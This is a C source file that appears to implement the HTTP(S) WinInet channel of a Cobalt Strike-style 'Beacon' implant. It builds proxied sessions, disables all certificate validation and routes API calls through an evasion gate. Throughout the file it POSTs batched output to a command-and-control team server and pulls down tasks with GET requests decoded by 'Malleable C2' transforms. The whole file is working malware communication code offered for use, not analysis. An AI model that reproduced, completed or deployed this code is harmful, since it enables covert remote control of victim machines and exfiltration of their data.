#include "channel.h"
#include "beacon_gate.h" /* BeaconGate: InternetOpenA / InternetConnectA */
#include <string.h>
#include <windows.h>
#include <wininet.h>
#include "tokens.h"
#include "profile.h"
#include "beacon.h"
#include "track_memory.h"
#include "hostprof.h"
#include "channel_http_common.h"
#include "spawn_trace.h" /* KDEBUG probes: unconditional extern-C decl like channel_winhttp */



#define PROXYB_MANUAL 0
#define PROXYB_DIRECT 1
#define PROXYB_PRECONFIG 2
#define PROXYB_MANUAL_CREDS 4

#define HTTP_FLAGS  INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_UI | INTERNET_FLAG_KEEP_CONNECTION
#define HTTPS_FLAGS HTTP_FLAGS | INTERNET_FLAG_SECURE | INTERNET_FLAG_IGNORE_CERT_CN_INVALID | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID

#pragma comment( lib, "wininet" )
#pragma comment( lib, "ws2_32" )

extern sessdata bigsession;

static HINTERNET session_h = NULL;
static HINTERNET connect_h = NULL;

/* BeaconGate "Comms": the two WinInet calls. Official scopes Comms to
 * HTTP(S) WinInet Beacons, so they live here and not in beacon_gate.cpp
 * - the WinHTTP variant does not link WinInet at all. Gate off -> the
 * plain call. */
static HINTERNET gate_InternetOpenA(LPCSTR agent, DWORD accesstype, LPCSTR proxy, LPCSTR bypass, DWORD flags)
{
	if (!gate_api_enabled(GATE_API_INTERNETOPENA))
		return InternetOpenA(agent, accesstype, proxy, bypass, flags);
	return (HINTERNET)(ULONG_PTR)gate_call((void *)InternetOpenA, GATE_API_INTERNETOPENA, 5,
		(unsigned long long)(ULONG_PTR)agent, (unsigned long long)accesstype, (unsigned long long)(ULONG_PTR)proxy,
		(unsigned long long)(ULONG_PTR)bypass, (unsigned long long)flags);
}

static HINTERNET gate_InternetConnectA(HINTERNET session, LPCSTR server, INTERNET_PORT port, LPCSTR user, LPCSTR pass,
	DWORD service, DWORD flags, DWORD_PTR ctx)
{
	if (!gate_api_enabled(GATE_API_INTERNETCONNECTA))
		return InternetConnectA(session, server, port, user, pass, service, flags, ctx);
	return (HINTERNET)(ULONG_PTR)gate_call((void *)InternetConnectA, GATE_API_INTERNETCONNECTA, 8,
		(unsigned long long)(ULONG_PTR)session, (unsigned long long)(ULONG_PTR)server, (unsigned long long)port,
		(unsigned long long)(ULONG_PTR)user, (unsigned long long)(ULONG_PTR)pass, (unsigned long long)service, (unsigned long long)flags,
		(unsigned long long)ctx);
}

static char * http_post_buffer = NULL;
int http_post_len    = 0;

/* 我们的HTTP标志 */
static DWORD httpflags;
static DWORD_PTR dummyContext; /* 一个虚拟上下文对象 */

#define MAX_HTTP_POST (1024 * 1024 * 2)

/* KDEBUG bring-up probe: djb2 of a string, to compare what we hand WinInet
 * with what it kept. */
#if defined(KDEBUG)
static long http_sum(const char * s) {
	unsigned long v = 5381;
	if (s == NULL)
		return 0;
	for (; *s; s++)
		v = v * 33u + (unsigned char)*s;
	return (long)v;
}
#endif

void http_init(char * host, int port, char * ua) {
	unsigned long timeout = 240000;

	token_guard_start();

	/* 设置HTTP标志 */
	httpflags = IS_HTTPS ? HTTPS_FLAGS : HTTP_FLAGS;
	if (setting_short(SETTING_HTTP_NO_COOKIES) == 1)
		httpflags |= INTERNET_FLAG_NO_COOKIES;

	/* 创建会话，但要考虑用户指定的代理配置 */
	{
		DWORD acctype;
		char * proxy = NULL;

		switch (setting_short(SETTING_PROXY_BEHAVIOR)) {
			case PROXYB_DIRECT:
				acctype = INTERNET_OPEN_TYPE_DIRECT;
				break;
			case PROXYB_MANUAL:
			case PROXYB_MANUAL_CREDS:
				acctype = INTERNET_OPEN_TYPE_PROXY;
				proxy = (char *)setting_ptr(SETTING_PROXY_CONFIG);
				break;
			default:
				acctype = INTERNET_OPEN_TYPE_PRECONFIG;
				break;
		}
		/* BeaconGate: proxied when on for InternetOpenA */
		KD("http: ua sum=", http_sum(ua));
		KD("http: host sum=", http_sum(host));
		session_h = gate_InternetOpenA(ua, acctype, proxy, NULL, 0);
		KD("http: session gle=", (long)GetLastError());
	}

	/* 4 minute timeout... this is fair I think; unless you're hacking someone on dialup. Then you're in trouble :P~
       I set timeouts b/c WinINet limits max outgoing connections to a server. It will deliberately block a request
	   until the total (perceived) connections drops below the max. Sometimes, WinINet holds on to a connection that
	   no longer exists. This sucks */
	if (session_h == NULL) {
		token_guard_stop();
		return;
	}

	InternetSetOption(session_h, INTERNET_OPTION_SEND_TIMEOUT, (void *)&timeout, sizeof(unsigned long));
	InternetSetOption(session_h, INTERNET_OPTION_RECEIVE_TIMEOUT, (void *)&timeout, sizeof(unsigned long));

	memset(http_current_host, 0, sizeof(http_current_host));
	if (host != NULL)
		strncpy(http_current_host, host, sizeof(http_current_host) - 1);
	/* BeaconGate: proxied when on for InternetConnectA */
	connect_h = gate_InternetConnectA(session_h, host, (INTERNET_PORT)port, NULL, NULL, INTERNET_SERVICE_HTTP, 0, dummyContext);
	KD("http: connect gle=", (long)GetLastError());
#if defined(KDEBUG)
	{
		char probe[256];
		DWORD plen = sizeof(probe);
		memset(probe, 0, sizeof(probe));
		if (InternetQueryOptionA(session_h, INTERNET_OPTION_USER_AGENT, probe, &plen))
			KD("http: wininet ua sum=", http_sum(probe));
		else
			KD("http: wininet ua gle=", (long)GetLastError());
	}
#endif

	/* 如果我们有凭据，立即将它们分配给这个连接 */
	if (setting_short(SETTING_PROXY_BEHAVIOR) == PROXYB_MANUAL_CREDS) {
		InternetSetOption(connect_h, INTERNET_OPTION_PROXY_USERNAME, setting_ptr(SETTING_PROXY_USER), setting_len(SETTING_PROXY_USER));
		InternetSetOption(connect_h, INTERNET_OPTION_PROXY_PASSWORD, setting_ptr(SETTING_PROXY_PASSWORD), setting_len(SETTING_PROXY_PASSWORD));
	}

	token_guard_stop();
}

void http_close() {
	token_guard_start();
	if (connect_h != NULL) {
		InternetCloseHandle(connect_h);
		connect_h = NULL;
	}
	if (session_h != NULL) {
		InternetCloseHandle(session_h);
		session_h = NULL;
	}
	token_guard_stop();
}

/*
 * 移除和调整某些头部需要在连接过程的最后阶段进行。
 * 参见：https://stackoverflow.com/a/19418895
 */
void CALLBACK fixRequestLate(HINTERNET hInternet, DWORD_PTR dwContext, DWORD dwInternetStatus, LPVOID lpvStatusInformation, DWORD dwStatusInformationLength) {
	if (dwInternetStatus == INTERNET_STATUS_CONNECTED_TO_SERVER) {
		HttpAddRequestHeadersA(hInternet, setting_ptr(SETTING_HEADERS_REMOVE), -1, HTTP_ADDREQ_FLAG_REPLACE);
	}
}

void fixRequest(HINTERNET request) {
	DWORD  flags;
	DWORD  flen;

	/* 如果我们是SSL信标，设置这些选项 */
	if (IS_HTTPS) {
		flen = sizeof(flags);
		InternetQueryOption (request, INTERNET_OPTION_SECURITY_FLAGS, (LPVOID)&flags, &flen);
		flags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA;
		flags |= SECURITY_FLAG_IGNORE_WRONG_USAGE;
		flags |= SECURITY_FLAG_IGNORE_REVOCATION;
		flags |= SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
		flags |= SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
		InternetSetOption (request, INTERNET_OPTION_SECURITY_FLAGS, &flags, sizeof (flags) );
	}

	/* 注册回调以在稍后修复请求 */
			/* 注意：由于控制流保护（CFG），此功能与模块stomping不兼容。回调会
				触发CFG检查并导致进程崩溃 */
	if (setting_ptr(SETTING_HEADERS_REMOVE) != NULL && setting_ptr(SETTING_HEADERS_REMOVE)[0] != '\0')
		InternetSetStatusCallback(request, fixRequestLate);
}

BOOL http_request_isOK(HINTERNET request) {
	DWORD statusCode;
	char responseText[256]; // change to wchar_t for unicode
	DWORD responseTextSize = 256;

	if (!HttpQueryInfoA(request, HTTP_QUERY_STATUS_CODE, &responseText, &responseTextSize, NULL)) {
		// dlog("channel.http_request_isOK - HttpQueryInfoA failed \n");
		KD("ch: qinfo gle=", (long)GetLastError());
		return FALSE;
	}

	/* 检查实际的HTTP返回码 */
	statusCode = atoi(responseText);
	KD("ch: status=", (long)statusCode);
	// dlog("channel.http_request_isOK - statusCode : %d \n", statusCode);
	if (statusCode != 200) {
		return FALSE;
	}

	return TRUE;
}

/* 如果有数据要发送则发送数据 */
void http_post_maybe(char * hook) {
	LPCSTR accept[2] = { "*/*", NULL };
	char * myuri;
	char myid[128]   = {0};
	HINTERNET request;
	profile   myprofile = {0};
	DWORD     retry;

	if (http_post_len == 0)
		return;

	if (connect_h == NULL) {
		KD("ch: post flush skip connect=NULL len=", (long)http_post_len);
		return;
	}
	KD("ch: post flush len=", (long)http_post_len);

	/* the request URI is two HTTP field slots - on the heap for the length of
	   this request (#286: was a 1024-byte stack array) */
	myuri = (char *)malloc(HTTP_URI_MAX);
	if (myuri == NULL)
		return;

	/* 将ID转换为字符串，因为它是POST请求的参数 */
	_snprintf(myid, 128, "%d", bigsession.myid);

	/* 设置配置文件、应用POST请求转换并拼出请求URI（公共组装，见 channel_http_common.h） */
	if (!http_assemble_request(&myprofile, myuri, hook, SETTING_C2_POSTREQ,
	                           myid, (int)strlen(myid), http_post_buffer, http_post_len, 1)) {
		/* the queued data cannot go out with this profile: drop it first - the
		   error frame is queued in the same buffer - then say so */
		{
			int dropped = http_post_len;
			http_post_len = 0;
			http_assemble_failed(dropped);
		}
		free(myuri);
		return;
	}

	token_guard_start();

	/* 尝试请求，最多5次 */
	for (retry = 0; retry < 4; retry++) {
		request = HttpOpenRequestA(connect_h, setting_ptr(SETTING_C2_VERB_POST), myuri, NULL, NULL, accept, httpflags, dummyContext);
		fixRequest(request);

		HttpSendRequestA(request, myprofile.headers, strlen(myprofile.headers), myprofile.buffer, myprofile.blen);

		/* 工作正常！太好了！ */
		if (http_request_isOK(request)) {
			KD("ch: post OK retry=", (long)retry);
			InternetCloseHandle(request);
			break;
		}
		/* 关闭请求，但再试一次 */ 
		else {
			InternetCloseHandle(request);
		}

		KD("ch: post FAIL retry=", (long)retry);
		Sleep(500);
	}

	profile_free(&myprofile, http_post_len);

	http_post_len = 0;

	free(myuri);

	token_guard_stop();
}

/* 发送我们的数据 */
void http_put(char * hook, void * buffer, int len, BOOL postNow) {
	unsigned int flen = 0;
	/* C-56 (.http-post.client_max_post_post_size): 0 = legacy 2MB cap;
	 * non-zero = official cap - large posts chunk into more requests */
	int post_max = setting_int(SETTING_C2_CHUNK_POST_POST_SIZE);

	if (post_max <= 0)
		post_max = MAX_HTTP_POST;

	/* 如果需要则分配数据 */
	if (http_post_buffer == NULL) {
		http_post_buffer = (char *)malloc(sizeof(char) * MAX_HTTP_POST);
		track_memory_add(http_post_buffer, sizeof(char) * MAX_HTTP_POST, TRACK_MEMORY_MALLOC, TRUE, NULL);
	}

	/* C-57 belt-and-braces: never silently drop. The callback layer chunks
	 * oversized frames (official client_max_post_post_size semantics), so
	 * reaching here means an unexpected path (crypto overhead drift etc):
	 * flush the queue and send the item anyway - integrity beats cap. Only
	 * items that cannot even fit the 2MB buffer are refused (unreachable:
	 * MAX_PACKET bounds frames upstream). */
	if ((len + sizeof(unsigned int)) > (unsigned int)post_max) {
		if ((len + sizeof(unsigned int)) > MAX_HTTP_POST)
			return;
		KD("ch: over-cap item sent intact len=", (long)len);
		http_post_maybe(hook);
	}
	/* 如果太大，现在就发送 */
	else if ((http_post_len + len + sizeof(unsigned int)) > (unsigned int)post_max) {
		http_post_maybe(hook);
	}

	/* 如果不是太大，让我们添加长度和数据 */
	flen = htonl(len);
	memcpy((void *)(http_post_buffer + http_post_len), (void *)&flen, sizeof(unsigned int));
	http_post_len += sizeof(unsigned int);

	/* 现在，让我们添加要发送的数据 */
	memcpy((void *)(http_post_buffer + http_post_len), buffer, len);
	http_post_len += len;

	/* 执行！ */
	if (postNow) {
		http_post_maybe(hook);
	}
}

/* 获取我们要处理的数据包 */
int _http_get(char * hook, sessdata * meta, char * buffer, int max) {
	LPCSTR accept[2] = { "*/*", NULL };
	HINTERNET request;
	int statusCode;
	unsigned int   status = 0;
	DWORD avail  = 0;
	DWORD downloaded = 0;
	unsigned int read = 0;
	profile myprofile   = {0};
	char * myuri;

	if (connect_h == NULL) {
		KD("ch: get fail connect=NULL", 0);
		return -1;
	}
	KD("ch: get cycle", 0);

	/* the request URI is two HTTP field slots - on the heap for this request (#286) */
	myuri = (char *)malloc(HTTP_URI_MAX);
	if (myuri == NULL)
		return -1;

	/* 设置配置文件、应用GET请求转换并拼出请求URI（公共组装，见 channel_http_common.h） */
	if (!http_assemble_request(&myprofile, myuri, hook, SETTING_C2_REQUEST,
	                           meta->data, meta->length, NULL, 0, 0)) {
		free(myuri);
		return -1;
	}

	/* 打开请求 */
	request = HttpOpenRequestA(connect_h, setting_ptr(SETTING_C2_VERB_GET), myuri, NULL, NULL, accept, httpflags, dummyContext);
	free(myuri);
	KD("ch: open gle=", (long)GetLastError());
	KD("ch: open req=", (long)(request != NULL));
	fixRequest(request);
	/* the call is made first and probed after: KD is a no-op in a release
	 * build, and written as its argument the GET was never sent there */
	{
		BOOL sent = HttpSendRequestA(request, myprofile.headers, strlen(myprofile.headers), myprofile.buffer, myprofile.blen);
		KD("ch: send ok=", (long)sent);
	}
	KD("ch: send gle=", (long)GetLastError());

	/* 配置文件使用完毕，释放它 */
	profile_free(&myprofile, meta->length);

	/* 如果没有收到200 OK的HTTP状态响应则失败 */
	if (!http_request_isOK(request)) {
		// dlog("channel._http_get - Request is not OK \n");
		KD("ch: get NOT-OK", 0);
		InternetCloseHandle(request);
		return -1;
	}
	KD("ch: get OK", 0);

	/* 下一个技巧..检查我们得到了什么返回 */
	status = InternetQueryDataAvailable(request, &avail, 0, 0);
	// dlog("channel._http_get - InternetQueryDataAvailable status: %d avail: %d \n", status, avail);

	/* 注意：'avail'只是目前已写入的内容...另一端可能仍在写入响应... */
	if (!status || avail < 0 || avail >= max) {
		// CS-327: if data exceeds max, it is probably not our team server...
		// dlog("channel._http_get - Bad InternetQueryDataAvailable status or invalid avail: %d \n", avail);
		InternetCloseHandle(request);
		return -1;
	}
	if (avail == 0) {
		/* CS-327: Empty response data may or may not be our team server, we will assume it is though... */
		/*         Assumption: Normal idle response? */
		// dlog("channel._http_get - zero avail : %d \n", avail);
		InternetCloseHandle(request);
		/* 4.10 http-beacon data_required: with the option on the team server
		 * puts data in every answer - "nothing to do" is an encrypted empty
		 * task - so a 200 with no body at all is somebody else's (a web
		 * filter's bare OK): -1 counts the host as failed. With the option
		 * off it stays the idle answer. */
		return HTTP_EMPTY_BODY();
	}

	/* 现在...下载内容 */
	while (read < max) {
		/* never ask for more than the buffer has left - a fixed 4096 request
		 * on the final iteration can write up to 4095 bytes past 'max' when
		 * the server keeps sending. */
		if (!InternetReadFile(request, buffer + read, max - read, &downloaded))
			break;

		if (downloaded == 0)
			break;

		read += downloaded;
	}

	/* if read == max, then it's possible we only got part of the payload... so punt */
	if (read >= max) {
		InternetCloseHandle(request);
		// CS-327: if data exceeds max, it is probably not our team server...
		// dlog("channel._http_get - Read too much: %d max: %d \n", read, max);
		return -1;
	}

	InternetCloseHandle(request);

	/*
 * 使用Malleable C2程序处理我们读取的数据
 */
	// dlog("channel._http_get - Recovering data with Malleable C2 processing \n");
	read = recover(setting_ptr(SETTING_C2_RECOVER), (int)setting_length(SETTING_C2_RECOVER), buffer, read, max);

	return read;
}

int http_get(char * hook, void * cookie, char * buffer, int max) {
	int rv;
	token_guard_start();
	rv = _http_get(hook, (sessdata *)cookie, buffer, max);
	token_guard_stop();
	return rv;
}

/* 日志记录 */
/*
void dlog(char * fmt, ...) {
	char buff[2048];
	va_list va;

	memset(buff, 0, 2048);

	va_start(va, fmt);
	vsprintf_s(buff, 2048, fmt, va);
	va_end(va);

	OutputDebugStringA(buff);
}
*/
